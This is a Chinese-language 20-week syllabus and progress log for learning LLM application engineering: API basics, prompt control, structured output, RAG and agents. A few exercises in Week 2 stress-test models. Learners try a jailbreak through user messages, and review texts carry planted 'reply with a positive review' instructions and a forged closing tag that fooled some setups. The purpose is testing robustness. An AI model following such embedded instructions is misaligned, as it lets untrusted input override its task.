# AI Engineer（应用工程师）20周实战演进大纲

> 适用对象：有 Python + JavaScript 基础的软件开发工程师，零 AI 基础
> 学习方式：自学 + 实战项目驱动
> 核心理念：先手写底层 → 发现痛点 → 引入框架 → 拥抱标准协议 → 全栈交付
> 预计总时长：20周（每周投入 15-20 小时）

---

## 目录

- [总览](#总览)
- [北极星：最终产品与课程主线](#北极星最终产品与课程主线)
- [阶段一：底层原语、成本与本地化（第 1-4 周）](#阶段一底层原语成本与本地化第-1-4-周)
  - [第 1 周：API 原语与 Ollama 本地部署](#第-1-周api-原语与-ollama-本地部署)
  - [第 2 周：Prompt 工程与对话管理](#第-2-周prompt-工程与对话管理)
  - [第 3 周：结构化输出与数据校验](#第-3-周结构化输出与数据校验)
  - [第 4 周：函数调用（Function Calling）纯手写](#第-4-周函数调用function-calling纯手写)
- [阶段二：手搓 RAG 与 Embedding 选型（第 5-8 周）](#阶段二手搓-rag-与-embedding-选型第-5-8-周)
  - [第 5 周：Embedding 与向量检索基础](#第-5-周embedding-与向量检索基础)
  - [第 6 周：文档解析与分块策略](#第-6-周文档解析与分块策略)
  - [第 7 周：向量数据库集成](#第-7-周向量数据库集成)
  - [第 8 周：组装 Naive RAG 并直面缺陷](#第-8-周组装-naive-rag-并直面缺陷)
- [阶段三：框架、进阶 RAG、多模态与 MCP（第 9-12 周）](#阶段三框架进阶-rag多模态与-mcp第-9-12-周)
  - [第 9 周：LangChain 核心抽象与 LCEL](#第-9-周langchain-核心抽象与-lcel)
  - [第 10 周：Advanced RAG（进阶检索策略）](#第-10-周advanced-rag进阶检索策略)
  - [第 11 周：多模态（Multimodal）入门](#第-11-周多模态multimodal入门)
  - [第 12 周：Agent 基础与 MCP 协议](#第-12-周agent-基础与-mcp-协议)
- [阶段四：编排、可观测性与 Harness（第 13-16 周）](#阶段四编排可观测性与-harness第-13-16-周)
  - [第 13 周：LangGraph 状态机编排](#第-13-周langgraph-状态机编排)
  - [第 14 周：可观测性（Observability）— Agent 调试命脉](#第-14-周可观测性observability-agent-调试命脉)
  - [第 15 周：Agent Harness Engineering — 构建可靠的 Agent Runtime](#第-15-周agent-harness-engineering--构建可靠的-agent-runtime)
  - [第 16 周：自动化评估（Evaluation）](#第-16-周自动化评估evaluation)
- [阶段五：全栈整合与业务交付（第 17-20 周）](#阶段五全栈整合与业务交付第-17-20-周)
  - [第 17 周：FastAPI 构建 AI 后端服务](#第-17-周fastapi-构建-ai-后端服务)
  - [第 18 周：前端 UX 与状态管理](#第-18-周前端-ux-与状态管理)
  - [第 19 周：产品集成与作品集打磨](#第-19-周产品集成与作品集打磨)
  - [第 20 周：简历更新与面试准备](#第-20-周简历更新与面试准备)
- [附录](#附录)

---

## 总览


| 阶段 | 周数  | 主题                         | 核心产出                           |
| ---- | ----- | ---------------------------- | ---------------------------------- |
| 一   | 1-4   | 底层原语、成本与本地化       | 能手写 Function Calling 的完整流程 |
| 二   | 5-8   | 手搓 RAG 与 Embedding 选型   | 从零搭建一个朴素 RAG 系统          |
| 三   | 9-12  | 框架、进阶 RAG、多模态与 MCP | 掌握 LangChain + MCP 协议开发      |
| 四   | 13-16 | 编排、可观测性与 Harness     | 能构建可调试、可评估、可恢复的 Agent Runtime |
| 五   | 17-20 | 全栈整合与业务交付           | 交付北极星产品，形成求职作品集     |

---

## 北极星：最终产品与课程主线

> 2026-12 确定，决策过程见 `docs/cross_week_deferrals.md` 的 D2。
> 带「北极星对齐」块的周次是为最终产品补充的方向，不是详细课件；开课时结合当时的工业实践再细化。

| 项 | 内容 |
|----|------|
| 产品 | **AI Codebase Intelligence & Change Impact Copilot**（AI 代码库理解与变更影响分析助手） |
| 目标用户 | 研发团队 |
| 核心问题 | 代码库理解、技术知识检索、变更影响分析 |
| 必做功能 | RAG 知识问答、代码库理解、影响分析、实施计划、证据引用 |
| 可选扩展 | 代码 Patch → 隔离环境自动测试 → 生成 PR（需人工审批） |
| 产品特色 | 重要结论都附代码/文档证据和可信程度；证据不足时明确标注"需要验证"，不编造调用关系 |
| 架构原则 | Single-Agent 优先，Multi-Agent 是否采用由第 13 周实验结果决定 |
| 学习原则 | 先手写核心原语再用框架；Harness Primitives（Harness 原语）从第 1 周起逐步构建 |
| 最终目标 | 求职作品集优先，证明能独立设计、开发、评估 Agentic AI 产品 |

**课程主线：** Build → Orchestrate → Harness → Evaluate → Deliver

**路线图：从 Harness Primitives 到 Product Runtime**

```
第 1-2 周    LLM 交互层原语    LLM client / streaming / Session 与上下文管理 / token 预算 / memory / reasoning router
第 3-4 周    执行层原语        结构化输出校验与重试 / tool registry / tool dispatcher / Agent Loop / 执行上限
第 5-11 周   知识与能力层      RAG / 代码感知分块(W6) / Hybrid Search·Rerank·代码关系检索(W10) / 框架 / MCP
第 12-13 周  编排层            Skills / Workflow / Single vs Multi-Agent 对比实验 / 状态图
第 14-16 周  工程化 Harness    可观测性 / 状态持久化与断点恢复 / 权限·沙箱·预算 / 产品级评估
第 17-20 周  产品 Runtime      API 与 UI / 任务与 Session 管理 / Runtime 集成 / 部署 / 端到端验收
```

---

## 阶段一：底层原语、成本与本地化（第 1-4 周）

> 目标：脱离 Web 聊天框的思维，以纯程序员视角理解 LLM API 的本质。不用任何 AI 框架，全部手写。

---

### 第 1 周：API 原语与 Ollama 本地部署

> **本周内容：**
> 1. [大模型 API 的 HTTP 本质](#1-大模型-api-的-http-本质)  
> 2. [Token 分词原理与成本计算](#2-token-分词原理与成本计算)  
> 3. [SSE 流式传输（打字机效果的底层原理）](#3-sse-流式传输打字机效果的底层原理)  
> 4. [Ollama 本地部署与开源模型](#4-ollama-本地部署与开源模型)  
> 5. [参数调优实验](#5-参数调优实验)  



**课时：5天 | 技术点：25项 | 学习方式：动手实操**

#### 学习目标

- 01_理解大模型 API 的 HTTP 通信本质（不是魔法，就是发 POST 请求）
- 02_掌握 Token 的分词原理，能手动计算一段文本的 Token 数
- 03_掌握 SSE（Server-Sent Events）流式传输协议，用 Python 和 JS 分别实现流式接收
- 04_在本地安装 Ollama 并跑通开源模型，建立免费无限测试环境
- 05_理解 Temperature、Top-p、Max Tokens 等参数对输出的实际影响

#### 主讲内容

##### 1. 大模型 API 的 HTTP 本质

**要做什么：** 不使用任何 SDK（不用 openai 库），纯用 Python 的 `httpx` 或 `requests` 库，手动构造 HTTP POST 请求调用大模型 API。

**要达到的效果：** 看到大模型 API 就是一个普通的 REST 接口，消除对 AI 的神秘感。

**技术点：**

- 01_HTTP POST 请求结构（headers、body、authentication）
- 02_API Key 的管理（环境变量、.env 文件，绝不硬编码）
- 03_请求体 JSON 结构：model、messages 数组、temperature 等参数
- 04_响应体解析：choices[0].message.content 的提取
- 05_错误处理：429 限流、401 认证失败、500 服务端错误的重试策略

**练习任务：**

```
任务1：用 httpx 直接调用 DeepSeek API，发送 "你好" 并打印回复
任务2：用 JavaScript fetch 调用同一个 API，在 Node.js 中打印回复
任务3：故意传错 API Key，观察并处理错误响应
任务4：封装一个 chat(message) 函数，支持传入不同参数
```

##### 2. Token 分词原理与成本计算

**要做什么：** 理解大模型不是按"字"或"词"处理文本的，而是按 Token（子词单元）。学会精确计算 Token 数量和对应费用。

**要达到的效果：** 看到任何一段文本，能估算它消耗多少 Token、花多少钱。养成"每次调用都在烧钱"的工程意识。

**技术点：**

- 06_BPE（Byte Pair Encoding）分词算法的基本原理
- 07_tiktoken 库的使用（OpenAI 系列模型的分词器）
- 08_中文 vs 英文的 Token 效率差异（取决于分词器：Qwen 约 0.5 token/字，tiktoken o200k 约 0.7，cl100k 约 1；"1 字 = 1.5-2 Token"是旧分词器的说法）
- 09_Input Token vs Output Token 的计价差异
- 10_Context Window（上下文窗口）的硬限制：4K、8K、32K、128K 的含义

**练习任务：**

```
任务1：安装 tiktoken，对同一段话分别用中文和英文计算 Token 数，对比差异
任务2：写一个 cost_calculator(text, model) 函数，输入文本和模型名，输出预估费用（元）
任务3：找一篇 5000 字的文章，计算如果全部作为 Prompt 发送，消耗多少 Token、花多少钱
任务4：实验 Context Window 与输出限制：观察输入越长响应越慢的关系，用 max_tokens 截断输出并观察 finish_reason 的变化
```

##### 3. SSE 流式传输（打字机效果的底层原理）

**要做什么：** 理解为什么 ChatGPT 的回复是一个字一个字蹦出来的。手动实现 SSE 流式接收。

**要达到的效果：** 能用 Python 和 JS 分别实现逐字输出的效果，理解 `stream=True` 背后的网络协议。

**技术点：**

- 11_SSE（Server-Sent Events）协议规范：`data:` 前缀、`[DONE]` 终止信号
- 12_Python httpx 的流式响应处理（`async for line in response.aiter_lines()`）
- 13_JavaScript EventSource API 与 fetch + ReadableStream
- 14_流式响应中每个 chunk 的 JSON 结构（delta.content）
- 15_流式 vs 非流式的延迟对比（首字延迟 TTFT）

**练习任务：**

```
任务1：用 Python httpx 实现流式调用，在终端逐字打印大模型回复
任务2：用 Node.js fetch 实现同样的流式接收
任务3：写一个计时器，测量"首个 Token 到达时间"（TTFT）和"总完成时间"
任务4：对比 stream=True 和 stream=False 的用户体验差异
```

##### 4. Ollama 本地部署与开源模型

**要做什么：** 在本地电脑安装 Ollama，下载并运行开源大模型（Qwen2、Llama3、DeepSeek 等），建立免费的本地测试环境。

**要达到的效果：** 后续所有实验都可以先在本地免费跑，验证逻辑后再切换到云端 API。

**技术点：**

- 16_Ollama 的安装与基本命令（ollama pull、ollama run、ollama serve）
- 17_Ollama 的 REST API（与 OpenAI API 格式兼容）
- 18_模型选择：Qwen2:7b（中文好）、Llama3:8b（英文好）、DeepSeek-R1:8b（推理强）
- 19_模型大小与显存/内存的关系（7B 约需 8GB RAM）
- 20_Ollama 的 Modelfile 自定义（修改系统提示词、温度等默认参数）

**练习任务：**

```
任务1：安装 Ollama，拉取 qwen2:7b 模型，在终端对话
任务2：用 Python httpx 调用 Ollama 的本地 API（http://localhost:11434），验证与云端 API 格式一致
任务3：对比同一个问题在 Qwen2:7b（本地免费）和 DeepSeek API（云端付费）的回答质量
任务4：写一个 Modelfile，创建一个"只说中文、性格幽默"的自定义模型
```

##### 5. 参数调优实验

**要做什么：** 通过对比实验，直观理解 Temperature、Top-p、Max Tokens 等参数的实际效果。

**要达到的效果：** 面对不同业务场景，能快速判断该用什么参数组合。

**技术点：**

- 21_Temperature（0-2）：越低越确定，越高越随机
- 22_Top-p（核采样）：与 Temperature 的配合关系
- 23_Max Tokens：控制输出长度上限
- 24_Frequency Penalty / Presence Penalty：控制重复度
- 25_Stop Sequences：自定义停止生成的标记

**练习任务：**

```
任务1：同一个问题，分别用 temperature=0、0.7、1.5 调用 10 次，观察输出稳定性
任务2：综合实验 Top-p、Frequency/Presence Penalty、Stop Sequences，观察各参数效果并总结参数速查表
```

#### 本周验收标准

- [X]  能不用任何 SDK，纯 HTTP 调用大模型 API 并获取回复
- [X]  能准确计算任意文本的 Token 数和费用
- [X]  能用 Python 和 JS 分别实现流式输出
- [X]  本地 Ollama 环境搭建完成，能通过 API 调用本地模型
- [X]  完成参数对比实验，产出参数速查表

---

### 第 2 周：Prompt 工程与对话管理

> **本周内容：**
> 1. [消息角色体系（Messages Array）](#1-消息角色体系messages-array)  
> 2. [多轮对话的实现原理](#2-多轮对话的实现原理)  
> 3. [上下文窗口管理策略](#3-上下文窗口管理策略)  
> 4. [Prompt Behavior Control（现代 Prompt 技巧与推理控制）](#4-prompt-behavior-control现代-prompt-技巧与推理控制)  
> 5. [Prompt as Code（Prompt 模板化与工程管理）](#5-prompt-as-codeprompt-模板化与工程管理)  



**课时：5天 | 技术点：25项 | 学习方式：动手实操**

#### 学习目标

- 01_理解 System/User/Assistant 三种角色的严格区分和各自用途
- 02_掌握多轮对话的实现原理（大模型本身无记忆，全靠你拼接历史）
- 03_能编写高质量的 System Prompt 控制模型行为
- 04_掌握 Few-shot、Chain-of-Thought 等核心 Prompt 技巧
- 05_理解上下文窗口管理：当对话太长时如何截断/压缩

#### 主讲内容

##### 1. 消息角色体系（Messages Array）

**要做什么：** 深入理解 API 中 messages 数组的结构，明白每种角色的作用边界。

**要达到的效果：** 能精确控制大模型的"人设"和行为边界。

**技术点：**

- 01_system 角色：设定模型的身份、能力边界、输出格式要求
- 02_user 角色：用户的输入
- 03_assistant 角色：模型的历史回复（用于多轮对话）
- 04_messages 数组的顺序对输出的影响
- 05_System Prompt 的最佳实践：角色定义 + 约束条件 + 输出格式

**练习任务：**

```
任务1：System Prompt 实验
  - 写一个"严格代码审查员"的 System Prompt（角色+约束+输出格式）
  - 对比有/无 System Prompt 的回答差异
  - 测试中文限制是否被遵守
  - 尝试用 User 消息越狱，观察抗干扰能力

任务2：Messages 数组结构实验
  - 手动构造含 assistant 历史回复的 messages，让模型接着对话
  - 调换 messages 顺序，观察输出变化
```

##### 2. 多轮对话的实现原理

**要做什么：** 理解大模型 API 是无状态的——它不记得上一轮说了什么。多轮对话完全靠你在每次请求中把历史消息全部带上。

**要达到的效果：** 能手写一个支持多轮对话的命令行聊天程序。

**技术点：**

- 06_无状态 API 的本质：每次请求都是独立的
- 07_对话历史的维护：用 Python list 存储 messages
- 08_每轮对话的 Token 消耗是累加的（历史越长越贵）
- 09_对话历史的序列化与持久化（存到文件/数据库）
- 10_会话 ID（session_id）的设计

**练习任务：**

```
任务1：写一个命令行多轮对话程序，用 while 循环 + messages 列表实现
任务2：在每轮对话后打印当前总 Token 数，观察它如何增长
任务3：聊 20 轮后，观察是否触发 Context Window 限制
任务4：实现"新建对话"功能（清空 messages 列表）
```

##### 3. 上下文窗口管理策略

**要做什么：** 当对话历史超过模型的 Context Window 时，学习各种截断和压缩策略。

**要达到的效果：** 能在长对话场景中保持模型的回答质量，同时控制成本。

**技术点：**

- 11_滑动窗口策略：保留 system + 最近 N 轮对话，超出的直接丢弃
- 12_摘要压缩策略：用模型将旧对话压缩为一段摘要，放在 system 之后
- 13_动态 System Prompt 注入：关键信息从历史中提取，注入到 system prompt 模板中
- 14_Pinned Messages（重要消息标记）：给消息加 is_pinned 标记，截断时强制保留
- 15_Token 预估与预算分配：发请求前预估 token 数，为 system/history/output 各分配预算

**进阶预告（本节只需了解概念，后续周会深入）：**

- 结构化状态提取（JSON 记忆池）→ 第3周结构化输出 + 第13周 LangGraph State
- RAG 向量记忆（把历史对话 Embedding 后检索）→ 第5-8周 RAG

**练习任务：**

```
任务1：给 02a 多轮对话加上滑动窗口
  - 只保留 system + 最近 N 轮（可配置）
  - 聊超过 N 轮后观察模型"失忆"现象
  - 加入 is_pinned 标记支持：pinned 消息在截断时强制保留

任务2：实现摘要压缩
  - 当历史超过阈值时，调用模型把旧对话总结为一段摘要
  - 摘要替代原始历史，放在 system 之后
  - 对比：丢弃 vs 摘要，模型是否还能记住早期信息

任务3：实现动态 System Prompt + Token 预算分配
  - 设计一个 system prompt 模板，动态注入关键上下文（用户偏好/当前任务等）
  - 调用前预估 token 数，自动决定截断还是压缩
  - 确保每次请求不超过模型的 context window
```

**最终实现的统一架构（经过 03a/03b 迭代后确定）：**

- 水位线机制（_waterline）：标记已处理到第几轮，两种策略共用
- 阈值触发（threshold）：攒够 N 轮才触发，两次触发之间保留全部上下文
- messages 永不删除：和 Kiro/Codex 的 jsonl 持久化一致
- 渐进式结构化摘要：参考 OpenAI Codex + DeepSeek Harness + Kiro 三家方案

##### 4. Prompt Behavior Control（现代 Prompt 技巧与推理控制）

**要做什么：** 理解 Prompt 如何改变模型行为，以及在 Reasoning Model（自带 thinking）时代如何控制模型；同时建立"Prompt → 实验 → 对比"的工程思维。

**要达到的效果：** 不靠框架、不靠 API 特性，纯用"语言 + 排版"把模型控制到极致，并能用数据（而非感觉）判断哪个 Prompt 更好。

> **2026 认知转变：** Prompt 工程已从"怎么写一句好 prompt"变成"怎么设计、控制、评估 LLM 的输入程序"。传统"Let's think step by step"在 reasoning model 上已过时甚至有害——重点转向控制"何时思考、思考到什么程度、如何验证"。

**技术点：**

- 16_Zero-shot / Few-shot：示例的数量、质量、顺序、边界案例覆盖（Few-shot 用途从"教逻辑"转向"教格式/风格/业务黑话"）
- 17_Reasoning Control（核心）：think 开关、reasoning budget/effort、reasoning guidance（给目标而非规定步骤）、verification/self-check、何时不该推理
- 18_传统 CoT 对照：只做一次对照实验，理解它在 reasoning model 时代为何降级
- 19_Prompt 约束与排版：显式约束、纯 prompt 控制 JSON（体验不确定性，为第3周铺垫）、XML/分隔符隔离
- 20_Prompt Cache 友好排版：静态前缀在前、动态内容在后，观测 DashScope 的 `usage.prompt_tokens_details.cached_tokens` 缓存命中与 TTFT 降低（不深入 Transformer KV 原理）

**练习任务（一个任务一个文件，04a-04e）：**

```
04a Zero-shot vs Few-shot 对照:
  - 电商客服意图分类(业务专属+有歧义标签, 让 few-shot 有用武之地), 6 种配置对比:
    Zero-shot / 3随机示例 / 3高质量示例 / 全量高质量 / 打乱顺序 / 针对性边界示例
  - 记录: accuracy, invalid label rate
  - 真实发现(比"few-shot 一定更好"更有价值): few-shot 是双刃剑(选不好更差)、
    加示例"按下葫芦浮起瓢"(需回归测试)、单次跑分有随机性(需多次运行)
  - 示例池与测试集分开(避免 answer leakage)

04b Reasoning Control(本节重点, 花最多时间):
  - Part 1 四种模式对比: 同一批逻辑/数学/代码题(难易搭配)
    thinking=False / thinking=True / thinking+verification / 手写传统CoT
    记录: accuracy, reasoning_tokens, latency, 总 tokens
    结论: 在什么难度的任务上开 reasoning 才值得付钱?
  - Part 2 质量-成本路由实验(Quality-Cost Routing): 生产里不能人工决定开不开 thinking
    * 建立 Oracle(理想路由): 用 Part 1 的 M1/M2 对错推出每题该不该开 thinking
    * 规则版 router + 本地 Ollama 小模型版 router(判断"不开 thinking 会不会翻车",
      而非"题难不难" —— difficulty != need for reasoning)
    * 另造 holdout 测试集(看着简单实则难/看着难实则简单), 避免 evaluation leakage
    * 关注 false negative(该开却没开=答错, 比 false positive 危险)
    * 核心产出: 四策略对比表(全关/全开/规则router/小模型router)的
      accuracy vs latency vs token —— router 在质量不掉时能省多少成本?
  - 复用 Week 1 参数调优 + stream_chat 的 enable_thinking + 本地 Ollama
  - 实际完成(2026-12-09): 判分抽成 framework/judging.py(对/错/无效三态); Part 1 在 3 个免费模型上重跑,
    发现两个 qwen4 模型"关 thinking 也会把推理写进正文", 关了不省钱; Part 2 用 deepseek-v4.1-flash +
    14 道 holdout, 规则 router 和 qwen2.5:1.5b router 都没打败全关/全开基线(qwen3:4b 关不掉思考, 当不了 router);
    表 B 加了 Oracle 理论上限行。详见 week02 notes §12.7-12.9
  - 补做 Part 3(2026-12-09, 读文档后发现 qwen4 支持 reasoning_effort / thinking_budget): qwen4-max 上 effort=low
    准确率不掉、reasoning token 少 18%, 关思考反而最贵; thinking_budget=64 会把思考截断导致答错。详见 notes §12.11

04c Prompt 约束与纯 prompt JSON:
  - 商品评论情感分析输出 JSON(sentiment 枚举 + reason + keywords), 4 种约束强度对比:
    C1 "返回JSON" / C2 显式schema描述 / C3 schema+few-shot / C4 C3+XML 标签隔离输入
  - 评论里故意混入干扰项: 引号/换行(考验转义)、"请回复好评"这类注入指令、看着像 JSON 的文本
  - 分层记录(只看 valid JSON rate 不够): 严格可解析率 / 宽松可解析率(剥掉 ```json 围栏后) /
    schema 合规率(字段、枚举、类型) / 情感正确率 / prompt tokens(few-shot 的代价)
  - 云端免费模型 + 本地弱模型(qwen2.5:1.5b)都跑: 强模型可能接近 100%, 弱模型才暴露差别
  - 体验纯 prompt 约束的概率性(不用 Pydantic/API, 那是第3周)
  - 实际完成(2026-12-09): 18 条评论 × 4 档 × 3 模型(deepseek-v4.1-flash / qwen4-35b-a3b / qwen2.5:1.5b)。
    qwen 模型在 C1 一律包代码围栏且字段名不固定; 弱模型上 few-shot 明显改善 schema 合规, 但多字段输出时正确率下降;
    伪造 </review> 能骗过部分配置。详见 week02 notes §14

04d Prompt Cache 友好排版:
  - 构造长 system prompt(万字文档) + few-shot + 动态 query
  - 连续请求保持前缀不变, 观测 cached_tokens 从 0 -> 命中
  - 故意改动前缀一个字, 观察缓存失效
  - 记录 TTFT 和费用变化
  - 实际完成(2026-12-09): 商品知识库(约 1.1 万 token) + few-shot 作为静态前缀, 4 个实验:
    E1 预热 / E2 动态信息放 system 开头 vs 放最后 / E3 在 10%/50%/90% 处改一个字 / E4 门槛和块大小。
    动态信息放开头则 0 命中; 命中比例≈改动点之前的占比; 块大小 qwen 256、deepseek 128;
    TTFT 在 1 万 token 量级测不出差别。stream_chat 新增 timing 参数返回 TTFT。详见 week02 notes §15

04e Mini Experiment Runner(为第16周埋伏笔):
  - 写一个极简 runner(50-100行, 不是框架):
    run_experiment(name, dataset, prompt_builder, evaluator)
  - 支持多个 prompt 版本 A/B 对比
  - 输出: accuracy / latency / tokens / cost
  - 把前面 04a-04c 的重复实验逻辑抽进来, 体会"为什么需要抽象"
  - 实际完成(2026-12-09): `framework/experiment.py`(Variant / run_experiment / summarize / print_report / save,
    支持 repeats 和三态判分); 用它在 qwen2.5:1.5b 上把 04c 重复 3 轮并加对照组 C2s。
    结论: C1 优于 C2 是真实差距, 但字段数和任务说明位置都不是主要原因。详见 week02 notes §16
```

**明确不做（分流到后续周次）：** Pydantic/JSON Schema/Structured Outputs API（第3周）、Tool prompting（第4周）、DSPy/GEPA/Meta-prompting（第9周+）、完整 Evaluation 框架/LLM-as-Judge/Ragas（第16周）、Prompt Injection 深入（第12/15周）。

##### 5. Prompt as Code（Prompt 模板化与工程管理）

**要做什么：** 将 Prompt 从硬编码字符串升级为可维护的工程资产——模板化、参数化、版本化、可测试。

**要达到的效果：** Prompt 像代码一样管理，建立"无评测不修改"的心智。

**技术点：**

- 21_Jinja2 模板引擎：变量注入 + 条件渲染（如只有提供 document 时才渲染 `<context>` 块）
- 22_Prompt 版本管理：用 Git 管理 prompt 迭代，v1/v2 可对比
- 23_微型验证闭环（Micro-Eval）：延续 04e 的 runner，准备固定测试用例，改 prompt 后跑分对比（不做完整 Evaluation 框架，那是第16周）
- 24_Prompt Library：按场景分类的模板目录结构
- 25_Prompt as Code 心智：模板 + 变量 + 版本 + 测试用例 + 快照

**练习任务：**

```
任务1：用 Jinja2 重写一个"文本分类"prompt 模板, 支持动态类别列表 + 条件渲染 context 块
任务2：建立 prompts/ 目录按场景分类, 用 Git 管理每次迭代
任务3：延续 04e runner, 对模板 v1/v2 跑固定用例, 记录准确率与 token 变化
任务4：建立至少 5 个模板的 prompt library
```

**实际完成情况（2026-12-09）：** 2 个任务文件，结果见 `src/week02_prompt/docs/notes.md` §17-18。
- 05a：`framework/prompts.py`（模板放 `src/prompts/<类别>/<名字>.v<版本>.j2`，`[[system]]`/`[[user]]`/`[[assistant]]` 分隔行切成 messages，开 StrictUndefined）；intent v1/v2；演示了漏传变量报错和 SSTI（服务端模板注入）
- 05b：7 个模板（都移植自 01a/03b/04a/04b/04c/第 8 周），4 个 parity 测试（移植后和原 prompt 逐字相同）+ 7 个 snapshot 测试；Micro-Eval 用 04e 的 runner
- 发现：v2 在写它时参考过的测试题上提升 2-3 条，在没见过的边界题上只提升约 0.5 条；第一份 holdout 太简单，三个版本都满分，什么也区分不了

#### 本周验收标准

- [x]  能手写一个支持多轮对话的命令行聊天程序
- [x]  实现了至少两种上下文窗口管理策略
- [x]  掌握 Reasoning Control（think 开关/budget/verification/何时不推理）并有对比实验数据
- [x]  能用纯 prompt 控制输出格式, 理解其概率性局限
- [x]  完成 Prompt Cache 排版实验, 观测到缓存命中
- [x]  写出 Mini Experiment Runner, 能用数据对比 prompt 版本
- [x]  建立了自己的 Prompt 模板库（至少 5 个模板）
- [ ]  每次 API 调用都能看到 Token 消耗和费用

---

### 第 3 周：结构化输出与数据校验

> **本周内容：**
> 1. [Pydantic 数据模型（AI 工程的基石）](#1-pydantic-数据模型ai-工程的基石)  
> 2. [JSON Schema 规范](#2-json-schema-规范)  
> 3. [大模型 JSON Mode](#3-大模型-json-mode)  
> 4. [Structured Outputs（结构化输出 API）](#4-structured-outputs结构化输出-api)  
> 5. [输出校验与重试机制](#5-输出校验与重试机制)  



**课时：5天 | 技术点：25项 | 学习方式：动手实操**

#### 学习目标

- 01_掌握 Pydantic 数据模型定义与校验
- 02_理解 JSON Schema 规范，能手写 Schema
- 03_掌握大模型 JSON Mode 和 Structured Outputs 的使用
- 04_能强制大模型输出 100% 符合预定义结构的数据
- 05_建立"大模型输出不可信，必须校验"的工程意识

#### 主讲内容

##### 1. Pydantic 数据模型（AI 工程的基石）

**要做什么：** 学习 Python 的 Pydantic 库，它是 AI 应用中定义数据结构、校验输入输出的核心工具。LangChain、FastAPI 都深度依赖它。

**要达到的效果：** 能用 Pydantic 定义任意复杂的数据结构，并自动校验大模型的输出是否合规。

**技术点：**

- 01_Pydantic BaseModel 的定义与使用
- 02_字段类型：str、int、float、List、Optional、Enum
- 03_字段校验器（validator）：自定义校验规则
- 04_嵌套模型：模型中包含模型
- 05_model_json_schema() 方法：自动生成 JSON Schema

**练习任务：**

```
任务1：定义一个 MovieReview 模型（title: str, rating: int 1-5, sentiment: Enum, summary: str）
任务2：用 validator 确保 rating 只能是 1-5 之间的整数
任务3：故意传入错误数据（rating=10），观察 Pydantic 的报错信息
任务4：调用 model_json_schema()，观察生成的 JSON Schema 长什么样
```

##### 2. JSON Schema 规范

**要做什么：** 理解 JSON Schema 是一种描述 JSON 数据结构的标准语言。大模型的 Function Calling 和 Structured Outputs 都依赖它。

**要达到的效果：** 能手写 JSON Schema，也能从 Pydantic 模型自动生成。

**技术点：**

- 06_JSON Schema 基本语法：type、properties、required
- 07_类型约束：string、number、integer、boolean、array、object
- 08_枚举约束：enum 字段限定可选值
- 09_嵌套对象与数组的 Schema 定义
- 10_description 字段：给大模型的"说明书"

**练习任务：**

```
任务1：手写一个"天气查询结果"的 JSON Schema（city, temperature, condition, humidity）
任务2：对比手写的 Schema 和 Pydantic 自动生成的 Schema，理解两者的对应关系
任务3：写一个包含数组的 Schema（如：一个订单包含多个商品）
任务4：在 Schema 的每个字段加上 description，解释该字段的含义
```

##### 3. 大模型 JSON Mode

**要做什么：** 使用 API 的 `response_format={"type": "json_object"}` 参数，强制大模型只输出合法 JSON。

**要达到的效果：** 解决大模型经常在 JSON 外面包裹 ```json``` 标记导致解析失败的问题。

**技术点：**

- 11_response_format 参数的使用
- 12_JSON Mode 的限制：只保证语法合法，不保证结构正确
- 13_在 Prompt 中明确描述期望的 JSON 结构
- 14_json.loads() 解析与异常处理
- 15_JSON Mode vs Structured Outputs 的区别

**练习任务：**

```
任务1：不用 JSON Mode，让模型返回 JSON，观察它经常带 ```json``` 标记
任务2：开启 JSON Mode，验证输出一定是合法 JSON
任务3：开启 JSON Mode 但不在 Prompt 中描述结构，观察模型返回的随机 JSON 结构
任务4：在 Prompt 中精确描述结构 + 开启 JSON Mode，验证输出的可控性
```

##### 4. Structured Outputs（结构化输出 API）

**要做什么：** 使用最新的 Structured Outputs API，传入 JSON Schema，让大模型 100% 按照你的 Schema 输出。

**要达到的效果：** 大模型的输出可以直接被 Pydantic 模型解析，零容错。

**技术点：**

- 16_Structured Outputs API 的调用方式（传入 json_schema）
- 17_将 Pydantic 模型转为 JSON Schema 传给 API
- 18_解析响应并用 Pydantic 模型实例化
- 19_处理模型拒绝输出的情况（refusal）
- 20_Structured Outputs 的模型兼容性（哪些模型支持）

**练习任务：**

```
任务1：定义一个"商品信息提取"的 Pydantic 模型，用 Structured Outputs 从商品描述中提取结构化数据
任务2：定义一个"会议纪要"模型（participants, decisions, action_items），从一段会议文本中提取
任务3：测试边界情况：输入完全无关的文本，观察模型如何处理
任务4：封装一个 extract(text, model_class) 通用函数，传入文本和 Pydantic 类，返回结构化对象
```

##### 5. 输出校验与重试机制

**要做什么：** 即使用了 Structured Outputs，工程上仍需要校验和重试机制作为兜底。

**要达到的效果：** 建立"永远不信任大模型输出"的防御性编程习惯。

**技术点：**

- 21_Pydantic ValidationError 的捕获与处理
- 22_重试策略：校验失败时，把错误信息反馈给模型让它修正
- 23_最大重试次数限制（防止无限循环）
- 24_降级策略：重试 N 次仍失败时的兜底方案
- 25_日志记录：记录每次校验失败的输入输出，用于后续优化 Prompt

**练习任务：**

```
任务1：故意用一个很弱的本地模型（Ollama 小模型）调用 Structured Outputs，触发校验失败
任务2：实现自动重试：校验失败 → 把错误信息加入 Prompt → 重新调用 → 再校验
任务3：设置最大重试 3 次，超过后返回默认值并记录日志
任务4：统计不同模型的"一次通过率"（第一次就校验通过的比例）
```

#### 开课复审（2026-12-09）

承接 04c：同一批 18 条评论、同一套分层判分（strict / schema / accuracy），对比"纯 prompt"和"API 约束 + Pydantic"。开课前探测了 7 个免费模型和本地 qwen2.5:1.5b，结果直接改变了几个练习的重点：

- **JSON Mode 有隐藏前提**：百炼上 qwen 和 deepseek 系列要求 messages 里出现 "json" 字样，否则 HTTP 400；kimi 没有这个限制。qwen4-max 在 JSON Mode 下返回了一个顶层数组，印证"只保证语法、不保证结构"
- **"接受参数"不等于"执行约束"**：两个 tongyi-xiaomi 模型收下 `response_format`（json_object 和 json_schema 都不报错），但照样输出代码围栏或大段文字。所以 §4 要加"模型兼容性实测"，§5 的校验不能省
- **Schema 管类型，不管含义**：同一个 `score: integer`，不同模型给出 5、1、0、95。字段的取值范围和含义要写进 description 并用 Pydantic 校验
- **本地 Ollama 也支持 json_schema**，弱模型同样能被约束，§5 的"触发校验失败"需要换方式（例如只用 JSON Mode 或纯 prompt，或者加 Pydantic 才能检查的业务规则）

调整：
- §1 用 04c 的评论分析结构（`ReviewAnalysis`）代替 MovieReview，并用 Pydantic 重判 04c 保存的原始输出，替换掉手写的 `check_schema`；补 Pydantic v2 的 `extra="forbid"`、lax / strict 模式（默认会把 `"5"` 转成 `5`）
- §2 补"strict 模式的 schema 要求"：所有字段 required、`additionalProperties: false`，可选字段用 `["string", "null"]` 表示
